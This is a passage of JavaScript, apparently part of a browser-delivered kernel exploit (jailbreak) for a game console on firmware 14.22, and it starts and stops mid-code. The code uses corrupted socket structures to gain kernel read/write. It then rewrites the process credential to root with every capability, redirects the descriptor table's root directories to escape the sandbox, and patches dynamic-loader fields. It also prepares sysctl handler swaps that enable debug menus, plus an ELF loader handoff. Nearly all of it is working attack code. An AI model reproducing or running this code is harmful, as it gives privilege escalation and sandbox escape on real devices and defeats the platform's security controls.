                        throw new Error("elfldr-fd-table-after-pipe-" + hex64(table));
                    count = u32(await kread2(table, 4), 0);
                    if (count < 4 || count > 0x100000)
                        throw new Error("elfldr-fd-count-after-pipe-" + count);
                    var pf = await fileData(table, count, pipeR2, "pipe");
                    live.kpipeAddr = pf.data;
                    /* The SDK primitive rewrites bytes 0x00..0x1f of this
                     * empty pipe.  Snapshot them so the dedicated fds can be
                     * closed normally once the payload thread has exited. */
                    live.pipeBefore = await kread2(pf.data, 0x20);
                    live.kdataBase = KSYM.allproc + slide - 0x28d9ea0n;
                    if (live.kdataBase !== link + 0xce0000n ||
                            (live.kdataBase & 0xfffn) !== 0n)
                        throw new Error("elfldr-kdata-preflight-" + hex64(live.kdataBase));
                    /* The retained native plan lives on workerHandle; the
                     * top-level proof object deliberately does not mirror it. */
                    var nativeAddresses = proven && proven.workerHandle &&
                        proven.workerHandle.plan && proven.workerHandle.plan.addresses;
                    if (!nativeAddresses || nativeAddresses.libkernelBase !== libkernel)
                        throw new Error("elfldr-libkernel-authority");
                    live.syscallPointer = nativeAddresses.libkernelBase + 0x1ba50n;
                    live.public = Object.freeze({ok: 1, firmware: proven.firmware,   /* the console's own firmware */
                        master: master, victim: victim, pipeRead: pipeR2, pipeWrite: pipeW2,
                        fdTableHex: hex64(table), masterSocketHex: hex64(m.data),
                        victimSocketHex: hex64(v.data), masterPktoptsHex: hex64(m.pktopts),
                        victimPktoptsHex: hex64(v.pktopts), kpipeHex: hex64(pf.data),
                        kdataHex: hex64(live.kdataBase), syscallHex: hex64(live.syscallPointer),
                        overlapTargetHex: hex64(v.pktopts + 0x10n), markerHex: "0x13370000"});
                    return live;
                } catch (error) {
                    live.error = errText(error);
                    var undone = await closeElfldrHandoff(live);
                    if (undone.ok !== 1)
                        throw new Error(live.error + "; cleanup " + undone.error);
                    throw error;
                }
            }

            async function closeElfldrHandoff(live) {
                var out = {ok: 1, restored: 0, closed: 0, error: null}, closeList, j, r;
                if (!live || live.closed) return out;
                try {
                    if (live.kpipeAddr && live.pipeBefore) {
                        await kwrite(live.kpipeAddr, live.pipeBefore);
                        if (!sameBytes(await kread2(live.kpipeAddr, 0x20), live.pipeBefore))
                            throw new Error("pipe");
                    }
                    if (live.overlap) {
                        if ((await putBack(live.victimPktopts + 0x10n,
                                live.victimPktinfo, 8)) !== 1)
                            throw new Error("victim-pktinfo");
                        if ((await putBack(live.masterPktopts + 0x10n, live.masterPktinfo, 8)) !== 1)
                            throw new Error("pktinfo");
                        if ((await putBack(live.masterPktopts + 0xc0n, BigInt(live.masterTclass), 4)) !== 1)
                            throw new Error("tclass");
                        live.overlap = 0;
                    }
                    if (live.countMasterChanged) {
                        if ((await putBack(live.masterSocket, BigInt(live.masterCount), 4)) !== 1)
                            throw new Error("master-count");
                        live.countMasterChanged = 0;
                    }
                    if (live.countVictimChanged) {
                        if ((await putBack(live.victimSocket, BigInt(live.victimCount), 4)) !== 1)
                            throw new Error("victim-count");
                        live.countVictimChanged = 0;
                    }
                    out.restored = 1;
                } catch (error) {
                    out.ok = 0;
                    out.error = "elfldr-handoff-restore-" + errText(error);
                    return out;       /* never close a still-corrupted socket */
                }
                closeList = live.fds.slice().reverse();
                for (j = 0; j < closeList.length; j += 1) {
                    r = await callPolled(SYS.close, [closeList[j]]);
                    if (r.ok && r.rawReturn === 0n) out.closed += 1;
                    else {
                        out.ok = 0;
                        out.error = out.error || ("elfldr-close-" + closeList[j] + "-" +
                            (r.ok ? hex64(r.rawReturn) : r.errno));
                    }
                }
                live.closed = 1;
                return out;
            }

            /* The security block as it is now (debugSettings, at the top, reads
             * the same place the same way before anything is changed). Read
             * only: a processor write into it crashes the console. debugMode
             * is 1 when the block holds what the official loader's first stage
             * puts there: target id 0x82, token flag 0x01, security flags 0x14,
             * and the two QA flags; that is what puts the debug settings on.
             * Nothing here can throw: the row says why when it could not read. */
            async function debugFlagsAfter() {
                var out = {ok: 0, stable: 0, debugMode: 0}, a, b;
                try {
                    var s = KSYM.secflags + slide;
                    a = await kread2(s, 0x90);
                    b = await kread2(s, 0x90);
                    out.security = u32(a, 0);
                    out.target = a[9];
                    out.qa = u32(a, 0x24);
                    out.utoken = a[0x8c];
                    out.ok = 1;
                    out.stable = sameBytes(a, b) ? 1 : 0;
                    out.debugMode = out.stable === 1 && a[9] === 0x82 &&
                        (a[0x8c] & 0x01) === 0x01 && (out.security & 0x14) === 0x14 &&
                        (a[0x25] & 0x03) === 0x03 && (a[0x26] & 0x01) === 0x01 ? 1 : 0;
                } catch (error) { out.why = errText(error); }
                return Object.freeze(out);
            }
            /* Whatever fails in this step is said in its row; the run goes
             * on to its close (the repair is complete before this step). */
            try {
            /* the process the driver object names, as it was read the slow
             * way before the fast access existed (the driver object's kernel
             * address is not always to be found in the tables later) */
            oProc = (typeof oP === "bigint" && kptr(oP)) ? oP : await krd64(object + 8n);
            rt.procFromChain = kptr(procVa) ? u32(await kread2(procVa + BigInt(UCRED.pid), 4), 0) : null;
            rt.procFromObject = kptr(oProc) ? u32(await kread2(oProc + BigInt(UCRED.pid), 4), 0) : null;
            /* Our process again, after the repair. Three places name it, and
             * it is taken from the first that carries our id and whose
             * address space and top-level table are found again whole, in
             * this order: the process our tables were found through; the one
             * the driver object names; the kernel's list of all processes
             * (the first in it that carries our id: looked through when
             * neither of the others is ours, and again when one is but its
             * address space or its table is not found again). The address
             * space of a process is read again from the process (+0x200);
             * when that is not a whole address space, the one the own step
             * found is tried as well (the repair read the kernel's
             * bookkeeping through its structure). The structure at +0x1d8 of
             * the address space must name the page-table structure at
             * +0x2e8, and the top-level table must have the slot in which the
             * address space maps its own.
             * Every read here is made both ways and must agree; one that
             * never does ends the step (nothing is written), as before. A
             * copy that agreed but is not whole only rules out its candidate.
             * All of it is done a second time when nothing was whole the
             * first time, the ids included: a copy can be wrong for one read,
             * both ways alike, and right at the next read of its page (the
             * failure of a session,  as the model suite makes it). What is
             * wrong for good is wrong the second time too, and the step stops
             * as it did. These decisions were once single reads:
             * one session stopped at this gate on one. */
            var vmK = 0n, rootFound = null, rootFirst = null, rootProcs = [], rootList = [], rootListDone = 0,
                rootPn = 0n, rootTriesP = 0, rootPpid = 0, rootDone = {}, rootCands, rootPass, rootC, rootSp, rootS,
                rootR, rootThere, rootGo, pidC, pidO;
            rt.tried = [];
            /* what a candidate came to, said once */
            function rootSay(text) {
                if (rt.tried.indexOf(text) < 0) rt.tried.push(text);
            }
            /* the kernel's list of all processes, looked through for our id:
             * the first process in it that carries it */
            async function rootLookList() {
                if (rootListDone) return rootList;
                rootListDone = 1;
                rootPn = await krd64(KSYM.allproc + slide);
                while (rootPn !== 0n && kptr(rootPn) && rootTriesP < 1024 && rootList.length === 0) {
                    rootPpid = u32(await kread2(rootPn + BigInt(UCRED.pid), 4), 0);
                    rootTriesP += 1;
                    if (rootPpid === proven.pid) rootList.push(rootPn);
                    else rootPn = await krd64(rootPn);
                }
                rt.listTries = rootTriesP;
                return rootList;
            }
            /* an address space read again, taken only whole */
            async function rootSpace(procC, vmC) {
                var outC = {ok: 0, proc: procC, vm: vmC, self: 0n, cr3: 0n, pa: 0n, page: null, entry: 0n,
                    why: null, stage: "address-space"};
                if (!kptr(vmC)) { outC.why = "krw-own-address-space-unknown"; return outC; }
                outC.self = await krd64(vmC + 0x1d8n);
                if (outC.self !== vmC + 0x2e8n) { outC.why = "krw-own-address-space-unknown"; return outC; }
                outC.cr3 = await krd64(vmC + 0x310n);
                outC.pa = outC.cr3 & ~0xfffn;
                if (outC.pa < 0x1000n || outC.pa >= 0x1000000000n) {
                    outC.why = "krw-own-table-unknown-" + hex64(outC.cr3);
                    return outC;
                }
                outC.stage = "own-table";
                outC.page = await tableRead(outC.pa);
                outC.entry = u64(outC.page, SD * 8);
                if (!(outC.entry & 1n)) { outC.why = "krw-own-table-no-self-slot"; return outC; }
                outC.ok = 1;
                return outC;
            }
            /* a go: which processes carry our id; the ones named, then those
             * of the list, each once. Twice at most. */
            for (rootGo = 0; rootGo < 2 && rootFound === null; rootGo += 1) {
                if (rootGo === 1) {
                    /* the ids again, and the list again */
                    pidC = kptr(procVa) ? u32(await kread2(procVa + BigInt(UCRED.pid), 4), 0) : null;
                    pidO = kptr(oProc) ? u32(await kread2(oProc + BigInt(UCRED.pid), 4), 0) : null;
                    rootListDone = 0;
                    rootList = [];
                    rootTriesP = 0;
                } else {
                    pidC = rt.procFromChain;
                    pidO = rt.procFromObject;
                }
                rootProcs = [];
                rootThere = false;
                if (pidC === proven.pid) {
                    rootProcs.push(["the process our tables were found through", procVa]);
                    rootThere = procVa === oProc;
                }
                if (pidO === proven.pid && !rootThere) rootProcs.push(["the driver object", oProc]);
                /* neither names our process: the list must */
                if (rootProcs.length === 0 && (await rootLookList()).length === 0) {
                    rootSay("no process of ours: " + pidC + "-" + pidO + "-" + rootTriesP);
                    if (rootGo === 0) {
                        rootFirst = {stage: "process", vm: 0n, self: 0n, cr3: 0n, entry: 0n,
                            why: "krw-process-unknown-" + pidC + "-" + pidO + "-" + rootTriesP};
                        continue;
                    }
                    throw new Error("krw-process-unknown-" + pidC + "-" + pidO + "-" + rootTriesP);
                }
                rootDone = {};
                for (rootPass = 0; rootPass < 2 && rootFound === null; rootPass += 1) {
                    rootCands = rootProcs;
                    if (rootPass === 1) {
                        rootCands = [];
                        rootList = await rootLookList();
                        for (rootC = 0; rootC < rootList.length; rootC += 1) rootCands.push(["the list of processes", rootList[rootC]]);
                    }
                    for (rootC = 0; rootC < rootCands.length && rootFound === null; rootC += 1) {
                        if (rootDone[hex64(rootCands[rootC][1])]) continue;
                        rootDone[hex64(rootCands[rootC][1])] = 1;
                        if (rt.procHex === undefined) rt.procHex = hex64(rootCands[rootC][1]);
                        rt.stage = "address-space";
                        vmK = await krd64(rootCands[rootC][1] + 0x200n);
                        /* the address space from the process; then the one the own step found, when it is another */
                        rootSp = [vmK];
                        if (rootCands[rootC][1] === pOwn && vmOwn !== 0n && vmOwn !== vmK) rootSp.push(vmOwn);
                        for (rootS = 0; rootS < rootSp.length && rootFound === null; rootS += 1) {
                            rootR = await rootSpace(rootCands[rootC][1], rootSp[rootS]);
                            rootR.where = rootCands[rootC][0] + ", " + (rootS === 0 ? "the address space from the process" :
                                "the address space the own step found");
                            if (rootR.ok === 1) rootFound = rootR;
                            else {
                                rootSay(rootR.where + ": " + rootR.why);
                                if (rootFirst === null) rootFirst = rootR;
                            }
                        }
                    }
                }
            }
            /* how many times more than once all of it was done (0 on a healthy run) */
            rt.again = rootGo - 1;
            if (rootFound === null) {
                /* nothing whole: the row says what the first candidate came to */
                rt.stage = rootFirst.stage;
                rt.vmspaceHex = hex64(rootFirst.vm);
                rt.vmSelfHex = hex64(rootFirst.self);
                rt.vmExpectedHex = kptr(rootFirst.vm) ? hex64(rootFirst.vm + 0x2e8n) : null;
                rt.ownCr3Hex = hex64(rootFirst.cr3);
                rt.ownPml4EntryHex = hex64(rootFirst.entry);
                throw new Error(rootFirst.why);
            }
            procVa = rootFound.proc;
            rt.procHex = hex64(procVa);
            rt.vmspaceHex = hex64(rootFound.vm);
            rt.vmSelfHex = hex64(rootFound.self);
            rt.vmExpectedHex = hex64(rootFound.vm + 0x2e8n);
            rt.ownCr3Hex = hex64(rootFound.cr3);
            rt.ownPml4EntryHex = hex64(rootFound.entry);
            rt.foundBy = rootFound.where;
            /* the tables in use since the own step, and the address space it
             * found: the same ones, as they should be (said in the row; not
             * asked, for the repair that used them is complete and checked) */
            rt.sameTables = rootFound.pa === pml4Phys ? 1 : 0;
            rt.sameSpace = rootFound.vm === vmOwn ? 1 : 0;
            pml4Bytes = rootFound.page;
            pml4Phys = rootFound.pa;
            kcache = {};
            rt.ownTables = 1;
            rt.stage = "credential";
            credVa = await krd64(procVa + BigInt(UCRED.cred));
            if (!kptr(credVa)) throw new Error("krw-credential-unknown-" + hex64(credVa));
            var credBefore = await kread2(credVa, UCRED.size), credAfter = new Uint8Array(credBefore);
            put32(credAfter, 0x04, 0);                                  /* user */
            put32(credAfter, 0x08, 0);                                  /* real user */
            put32(credAfter, 0x0c, 0);                                  /* saved user */
            put32(credAfter, 0x10, 1);                                  /* one group */
            put32(credAfter, 0x14, 0);                                  /* real group: root */
            put32(credAfter, 0x18, 0);                                  /* saved group: root */
            put64(credAfter, 0x58, 0x4800000000000007n);                /* system core authorisation */
            put64(credAfter, 0x60, 0xffffffffffffffffn);                /* every capability */
            put64(credAfter, 0x68, 0xffffffffffffffffn);
            credAfter[0x83] = credBefore[0x83] | 0x80;                  /* first attribute byte */
            /* what is written must be there; else it is written again */
            var credGot = null, tCr;
            for (tCr = 0; tCr < 4; tCr += 1) {
                await kwrite(credVa, credAfter);
                credGot = await kread2(credVa, UCRED.size);
                if (sameBytes(credGot, credAfter)) break;
            }
            if (!sameBytes(credGot, credAfter)) throw new Error("krw-credential-readback");
            rt.changed = 0;
            for (i = 0; i < credBefore.length; i += 1) if (credBefore[i] !== credAfter[i]) rt.changed += 1;
            /* the kernel is asked who we are now (the syscalls our worker
             * can make); the saved group is read back from the credential */
            rt.uid = Number((await call(24, [])).rawReturn & 0xffffffffn);
            rt.euid = Number((await call(25, [])).rawReturn & 0xffffffffn);
            rt.gid = Number((await call(47, [])).rawReturn & 0xffffffffn);
            rt.egid = u32(await kread2(credVa + 0x18n, 4), 0);
            rt.ok = rt.uid === 0 && rt.gid === 0 ? 1 : 0;
            /* out of the sandbox: root and jail directory of the descriptors.
             * There is no syscall our worker can make to ask about the
             * sandbox, so what was written is read back instead. */
            var fdVa = await krd64(procVa + BigInt(UCRED.fd)), rootvnode = await krd64(KSYM.rootvnode + slide);
            rt.filedescHex = hex64(fdVa);
            rt.rootvnodeHex = hex64(rootvnode);
            rt.dirs = 0;
            if (kptr(fdVa) && kptr(rootvnode)) {
                var dirs = await kread2(fdVa, 0x20);
                var dirsRoot0 = u64(dirs, 0x10), dirsRoot1 = u64(dirs, 0x18);
                rt.dirsBefore = Object.freeze([hex64(dirsRoot0), hex64(dirsRoot1)]);
                await kwrite64(fdVa + 0x10n, rootvnode);
                await kwrite64(fdVa + 0x18n, rootvnode);
                var dirs2 = await kread2(fdVa, 0x20);
                rt.dirsAfter = Object.freeze([hex64(u64(dirs2, 0x10)), hex64(u64(dirs2, 0x18))]);
                if (u64(dirs2, 0x10) === rootvnode && u64(dirs2, 0x18) === rootvnode) rt.dirs = 1;
            }
            /* Every slot of the descriptor structure that names a directory
             * owns a reference on it, and the kernel gives one up for each
             * when the process ends. The two above were given none, so two are
             * taken here the kernel's own way: the root directory is opened
             * twice, and each descriptor is taken out of the table without
             * being closed (its file keeps its reference, and is forgotten).
             * When two cannot be taken the two slots are put back as they
             * were: nothing is left unbalanced.
             *
             * How the kernel of 14.22 keeps the descriptors of a process was
             * read there, in the code that gives a number out, installs the
             * file in it and closes it (every offset below rests on that):
             *  - the structure's first word names the table; the table's
             *    first word is its number of entries; the entries follow from
             *    +8, 0x30 bytes each, the file the first word of each;
             *  - at +0x20 of the structure is a bitmap, one bit for each
             *    entry, 64 to a word. The bit is set when a number is given
             *    out and cleared when the entry is closed, by a syscall or at
             *    the end of the process. An entry made empty by hand keeps
             *    its bit, and a close that finds an entry empty answers with
             *    an error and touches nothing else;
             *  - a new descriptor gets the first clear bit from the number
             *    at +0x2c upwards: which numbers these are depends on what
             *    else the process has open, so they are taken as the syscall
             *    gives them and never assumed.
             * One session got as far as this with root in hand, and stayed in
             * the sandbox: the second descriptor's entry read empty
             * (slot-1-0x0) a few milliseconds after the syscall that gave its
             * number. Nothing here empties an entry before that read, and the
             * file is installed before the syscall returns: so the likeliest
             * cause is another thread of this process, which closed a number
             * it remembered (the threads of the browser close descriptors of
             * their own from time to time, by number and not by the file that
             * is in it). So each descriptor is taken out as soon as its entry
             * is read; one that was closed before is replaced by another open,
             * and its number is kept taken from then on by a descriptor of
             * ours that is closed again at the end, so that the next open
             * gives another number. Whether a descriptor was taken out here
             * or had been closed already is read from its bit: still set, the
             * kernel has not closed it (the reference is taken); clear, it has
             * (the reference was given back: nothing is left).
             * The bitmap is asked only when, read beside the table, it says
             * of every other entry what the table says; else a descriptor
             * whose entry reads empty after the write is counted as taken
             * out, as it was before. At most eight descriptors are opened,
             * and while nothing is taken yet two closed ones end it (there is
             * nothing to balance then). A failed attempt leaves nothing
             * behind: the kernel closed that descriptor itself. If two cannot
             * be taken in the end, the slots are put back as before; a
             * reference that was taken by then stays taken (one too many on
             * the root directory, which is never given up), and the row names
             * the first that was closed and says how many it took: taken-N. */
            rt.dirsBalanced = 0;
            rt.dirsRestored = 0;
            if (rt.dirs === 1) {
                var opens9 = [], held9 = [], leak9 = [], bad9 = {}, why9 = "", seen9 = "", miss9 = 0, tab9 = 0n, map9 = 0n,
                    nfiles9 = 0, bits9 = -1, o9, op9, fd9, slot9, file9, all9, word9, bit9, i9;
                /* the structure of the descriptors: its first word names the table, at +0x20 is the bitmap */
                all9 = await kread2(fdVa, 0x38);
                tab9 = u64(all9, 0x00);
                map9 = u64(all9, 0x20);
                rt.dirsTableHex = hex64(tab9);
                if (!(kptr(tab9) && (tab9 & 7n) === 0n)) why9 = "table";
                if (!(kptr(map9) && (map9 & 7n) === 0n)) map9 = 0n;
                for (o9 = 0; why9 === "" && leak9.length < 2 && opens9.length < 8; o9 += 1) {
                    putBytes(OFF.buf, "/");
                    bytes[Number(base + BigInt(OFF.buf)) + 1] = 0;
                    op9 = await call(SYS.open, [at(OFF.buf), 0n, 0n]);
                    opens9.push(op9.ok ? hex64(op9.rawReturn) : ("errno-" + op9.errno));
                    if (!op9.ok || op9.rawReturn > 0x7fffffffn) { why9 = "open"; break; }
                    fd9 = op9.rawReturn;
                    /* a number that was taken away from us before is not used again: this descriptor only keeps it */
                    if (bad9[fd9.toString()] === 1) { held9.push(fd9); continue; }
                    if (o9 > 0) {
                        /* the structure is read again before every open but the first is looked at: another
                         * thread may be at work on the descriptors, and the table and the bitmap may lie
                         * elsewhere now (the bitmap is matched to the table anew) */
                        all9 = await kread2(fdVa, 0x38);
                        tab9 = u64(all9, 0x00);
                        map9 = u64(all9, 0x20);
                        bits9 = -1;
                        rt.dirsTableHex = hex64(tab9);
                        if (!(kptr(tab9) && (tab9 & 7n) === 0n)) { why9 = "table"; break; }
                        if (!(kptr(map9) && (map9 & 7n) === 0n)) map9 = 0n;
                    }
                    /* the table's number of entries and this descriptor's entry in one read
                     * (and, with it, every entry below it) */
                    if (fd9 < 0x400n) all9 = await kread2(tab9, 8 + Number((fd9 + 1n) * 0x30n));
                    else all9 = await kread2(tab9, 8);
                    nfiles9 = u32(all9, 0);
                    rt.dirsNfiles = nfiles9;
                    if (!(fd9 < nfiles9)) { why9 = "count"; break; }
                    slot9 = tab9 + 8n + fd9 * 0x30n;
                    file9 = fd9 < 0x400n ? u64(all9, 8 + Number(fd9 * 0x30n)) : await krd64(slot9);
                    if (!kptr(file9)) {
                        /* emptied before it was read: the descriptor was closed, and the kernel
                         * gave its reference back (another thread of this process, most likely) */
                        if (seen9 === "") seen9 = "slot-" + o9 + "-" + hex64(file9);
                        bad9[fd9.toString()] = 1;
                        /* while nothing is taken yet, two of these end it: there is nothing to balance */
                        if (leak9.length === 0) {
                            miss9 += 1;
                            if (miss9 >= 2) break;
                        }
                        continue;
                    }
                    /* the entry is made empty, and read so: written again while it is not */
                    if ((await putBack(slot9, 0n, 8)) !== 1) {
                        why9 = "readback-" + o9 + "-" + hex64(await krd64(slot9));
                        break;
                    }
                    /* taken out here, or had it been closed before the write? The bit of the
                     * entry is still set in the first case and clear in the second */
                    bit9 = -1;
                    if (map9 !== 0n && fd9 < 0x400n) {
                        word9 = await kread2(map9, 8 * (Number(fd9 >> 6n) + 1));
                        if (bits9 === -1) {
                            /* the bitmap is believed only when it says of every other entry what the table said a moment ago */
                            bits9 = 1;
                            for (i9 = 0; i9 < Number(fd9); i9 += 1) {
                                if (leak9.indexOf(BigInt(i9)) >= 0) continue;
                                if (((u64(all9, 8 + i9 * 0x30) !== 0n) ? 1 : 0) !==
                                        Number((u64(word9, (i9 >> 6) * 8) >> BigInt(i9 & 63)) & 1n)) { bits9 = -1; break; }
                            }
                        }
                        if (bits9 === 1) bit9 = Number((u64(word9, Number(fd9 >> 6n) * 8) >> (fd9 & 63n)) & 1n);
                    }
                    if (bit9 === 0) {
                        /* closed between the read of its entry and the write: nothing was taken out */
                        if (seen9 === "") seen9 = "closed-" + o9 + "-" + hex64(fd9);
                        bad9[fd9.toString()] = 1;
                        if (leak9.length === 0) {
                            miss9 += 1;
                            if (miss9 >= 2) break;
                        }
                        continue;
                    }
                    leak9.push(fd9);
                }
                /* the descriptors that only kept their numbers are closed the kernel's way */
                for (i9 = 0; i9 < held9.length; i9 += 1) {
                    try { await call(SYS.close, [held9[i9]]); } catch (error) {}
                }
                rt.dirsOpens = Object.freeze(opens9);
                rt.dirsWhy = leak9.length === 2 ? "" : (why9 || seen9) + (leak9.length > 0 ? ",taken-" + leak9.length : "");
                if (leak9.length === 2) rt.dirsBalanced = 2;
                else {
                    await putBack(fdVa + 0x10n, dirsRoot0, 8);
                    await putBack(fdVa + 0x18n, dirsRoot1, 8);
                    var back9 = await kread2(fdVa, 0x20);
                    if (u64(back9, 0x10) === dirsRoot0 && u64(back9, 0x18) === dirsRoot1) {
                        rt.dirsRestored = 1;
                        rt.dirs = 0;
                    }
                }
            }
            /* The record of the dynamic loader (what the process's +0x3e8
             * names). Its fields were read in the kernel of 14.22, and the
             * values seen on the console agree with them:
             *  +0x18 the module of libkernel: compared with other modules
             *      only (in sys_dynlib_dlsym, names asked of libkernel's
             *      handle are kept to a list while the handle is the
             *      module's): with 1 there nothing is libkernel's any more;
             *  +0xf0, +0xf8: the range of addresses from which a syscall may
             *      be issued directly (compared only): every address;
             *  +0x14c: whether the process was kept to its own directory
             *      when it began (library paths are looked up by it): as
             *      the descriptor says now.
             * Nothing else of it is written: the words at +0x118 are byte
             * counters there (the payloads of older firmware write them),
             * and the rest are flags with readers of their own. Each is
             * written only when it holds what it should (a pointer where a
             * pointer is, an address below the kernel's where one is), and
             * read back. */
            rt.dynlib = 0;
            var dyn = await krd64(procVa + BigInt(UCRED.dynlib));
            rt.dynlibHex = hex64(dyn);
            if (kptr(dyn)) {
                var dl = await kread2(dyn, 0x160), mainM = u64(dl, 0x10), libk = u64(dl, 0x18),
                    f0 = u64(dl, 0xf0), f8 = u64(dl, 0xf8), inside = u32(dl, 0x14c);
                rt.dynlibBefore = Object.freeze([mainM.toString(16), libk.toString(16), f0.toString(16), f8.toString(16), inside]);
                rt.dynlibLib = kptr(mainM) && kptr(libk) ? await putBack(dyn + 0x18n, 1n, 8) : -1;
                rt.dynlibRange = f0 < 0x800000000000n && f8 < 0x800000000000n && f0 <= f8 ?
                    (await putBack(dyn + 0xf0n, 0n, 8)) & (await putBack(dyn + 0xf8n, 0xffffffffffffffffn, 8)) : -1;
                rt.dynlibInside = -1;
                if (rt.dirs === 1 && (inside === 0 || inside === 1)) rt.dynlibInside = await putBack(dyn + 0x14cn, 0n, 4);
                rt.dynlib = rt.dynlibLib === 1 && (rt.dynlibRange === 1 || rt.dynlibRange === -1) ? 1 : 0;
            }
            rt.sandbox = rt.dirs === 1 && rt.dynlib === 1 ? 0 : 1;
            rt.out = rt.sandbox === 0 ? 1 : 0;
            rt.stage = "done";
            } catch (error) {
                rt.ok = 0;
                rt.error = String(error && error.message ? error.message : error).slice(0, 160);
            }
            await emit("ROOT", Object.freeze({ok: rt.ok, uid: rt.uid, euid: rt.euid, gid: rt.gid, egid: rt.egid,
                error: rt.error || null,
                filedescHex: rt.filedescHex || null, rootvnodeHex: rt.rootvnodeHex || null,
                stage: rt.stage || null, procHex: rt.procHex || null,
                foundBy: rt.foundBy || null, sameTables: rt.sameTables === undefined ? null : rt.sameTables,
                sameSpace: rt.sameSpace === undefined ? null : rt.sameSpace,
                tried: rt.tried && rt.tried.length ? Object.freeze(rt.tried) : null,
                again: rt.again === undefined ? null : rt.again,
                procFromChain: rt.procFromChain === undefined ? null : rt.procFromChain,
                procFromObject: rt.procFromObject === undefined ? null : rt.procFromObject,
                listTries: rt.listTries === undefined ? null : rt.listTries,
                vmspaceHex: rt.vmspaceHex || null, vmSelfHex: rt.vmSelfHex || null,
                vmExpectedHex: rt.vmExpectedHex || null, ownCr3Hex: rt.ownCr3Hex || null,
                ownPml4EntryHex: rt.ownPml4EntryHex || null, ownTables: rt.ownTables || 0,
                dynlibLib: rt.dynlibLib === undefined ? null : rt.dynlibLib, dynlibRange: rt.dynlibRange === undefined ? null : rt.dynlibRange,
                dynlibInside: rt.dynlibInside === undefined ? null : rt.dynlibInside,
                sandbox: rt.sandbox, out: rt.out, dirs: rt.dirs, dirsBalanced: rt.dirsBalanced, dirsRestored: rt.dirsRestored,
                dirsOpens: rt.dirsOpens || null, dirsTableHex: rt.dirsTableHex || null, dirsNfiles: rt.dirsNfiles || null,
                dirsWhy: rt.dirsWhy === undefined ? null : rt.dirsWhy,
                dynlib: rt.dynlib,
                dirsBefore: rt.dirsBefore || null, dirsAfter: rt.dirsAfter || null,
                dynlibBefore: rt.dynlibBefore || null,
                credHex: hex64(credVa), bytesChanged: rt.changed}));
            extra.root = Object.freeze({ok: rt.ok, uid: rt.uid, gid: rt.gid, sandbox: rt.sandbox, out: rt.out});

            /* ---- debug settings ----
             * Looked at here (never written: a store by the processor into
             * the block stops the console); what is done about it is the
             * step that follows, on the kernel's leaves. */
            try {
                extra.debug = await debugSettings(kread, kwrite, kread64, kwrite64, kwrite32, slide, kread2, krd64);
            } catch (error) {
                extra.debug = Object.freeze({ok: 0, error: String(error && error.message ? error.message : error).slice(0, 200)});
            }
            await emit("DEBUG", extra.debug);
            /* ---- debug settings: the leaves that userland asks the kernel ----
             * The console's "debug" settings are gated by flags in the
             * kernel's security block (looked at above). That block is not
             * written by the processor: on the console a write into it
             * stopped the console. Earlier runs which tried to have it
             * written by the device's own way (the unit that maps memory for
             * the devices) stopped the console right after the block
             * was read, having read nothing else but a page of the
             * kernel's code: neither is read or written here.
             * Userland has exactly one way to learn those flags: the kernel's
             * leaves machdep.rcmgr_*, asked for by name (read in the kernel
             * of 14.22). Each leaf is a record of 0x60 bytes in the kernel's
             * read-write data: the list it is on, its number and kind, two
             * arguments, a pointer to its name, a handler, a format, a
             * label, a description, and a mark that says it is approved.
             * The handler reads the block and answers with the flag; most of
             * them also end a process that asks without the capability for
             * it, so none is asked before its record is changed and read
             * again.
             * The kernel has a handler of its own for plain integer leaves
             * (hundreds of its leaves use it): it answers with the second
             * argument when the first is empty. So a leaf whose second
             * argument is 1 and whose handler is that one answers 1 to
             * whoever asks, and the block is never read.
             * The step always does bounded, name-first compatibility discovery.
             * Two small data clusters are read page by page. At least four
             * independently named core FreeBSD integer leaves from a fixed
             * seven-name pool must resolve uniquely and every one found must
             * agree on one live handler inside the kernel's executable image. The six
             * rcmgr leaves must also resolve uniquely, retain their safe
             * integer-record shape, and share one nonzero list pointer.
             * Every match is read again exactly before it is accepted. By
             * default no record is written and no leaf is asked. Only an
             * explicit WK1423DebugLeafEnable=true request enables a guarded,
             * transactional two-word replacement with verified rollback.
             * No leaf is asked before its record is changed and read again:
             * the kernel's handler that is then called is the one hundreds
             * of its leaves use, and it asks for no capability.
             * The leaves are those the public payloads' flags stand for
             * (QA bits 8, 9 and 16, the utoken bit 0): the debug menu, the
             * debug menu for PSM, BC SISR, the system-level debugger, PSM
             * intdev, and the utoken "store mode". The mini debug menu (QA
             * bit 25) is not among them and is left as it is. What the
             * kernel decides by itself through the block (it has thirty-three
             * places that read it) is not changed by this. The change lasts
             * until the console restarts. */
            var SYS_SYSCTL = 202, LEAF_ASK = 0x23000n;
            /* Discovery is the default. Enabling must be requested before
             * run() reaches this block; the normal page does not set it. */
            var LEAF_ENABLE_REQUESTED = root.WK1423DebugLeafEnable === true,
                LEAF_DISCOVERY_ONLY = !LEAF_ENABLE_REQUESTED;
            var LEAF_SCAN_GROUPS = Object.freeze({
                coreSources: Object.freeze({name: "approved-sources", lo: 0x2c22000n, hi: 0x2c23000n,
                    center: 0x2c22000n}),
                clusterB: Object.freeze({name: "targets", lo: 0x2c29000n, hi: 0x2c38000n,
                    center: 0x2c30000n})
            });
            /* The 14.22 ELF loaded in Ghidra has executable image offsets
             * [0, 0xce0000). 14.23 may move individual handler thunks, so a
             * guessed narrow thunk interval is not used. Exact names plus four
             * unanimous sources select the replacement handler, and every
             * source and target handler must still be aligned executable text. */
            var LEAF_EXEC_HI = 0xce0000n,
                LEAF_FALLBACK_RADII = Object.freeze([0x10000n, 0x20000n, 0x40000n,
                    0x80000n, 0x100000n, 0x200000n]);
            /* the six leaves, in the order they are changed: their names,
             * where their records lie in the image, and the pointers in them
             * as the kernel of 14.22 has them */
            var LEAVES = [
                {name: "rcmgr_debug_menu", at: 0x2c33060, namePtr: 0xffffffff81550b10n, handler: 0xffffffff80479398n, desc: 0xffffffff81565799n},
                {name: "rcmgr_debug_menu_for_psm", at: 0x2c330c0, namePtr: 0xffffffff8155b302n, handler: 0xffffffff804793a0n, desc: 0xffffffff8156f9a9n},
                {name: "rcmgr_bc_sisr", at: 0x2c33420, namePtr: 0xffffffff815117d9n, handler: 0xffffffff804793e8n, desc: 0xffffffff815657c8n},
                {name: "rcmgr_sl_debugger", at: 0x2c33000, namePtr: 0xffffffff8156f997n, handler: 0xffffffff80479390n, desc: 0xffffffff81511794n},
                {name: "rcmgr_psm_intdev", at: 0x2c32fa0, namePtr: 0xffffffff81565788n, handler: 0xffffffff80479388n, desc: 0xffffffff814c8b47n},
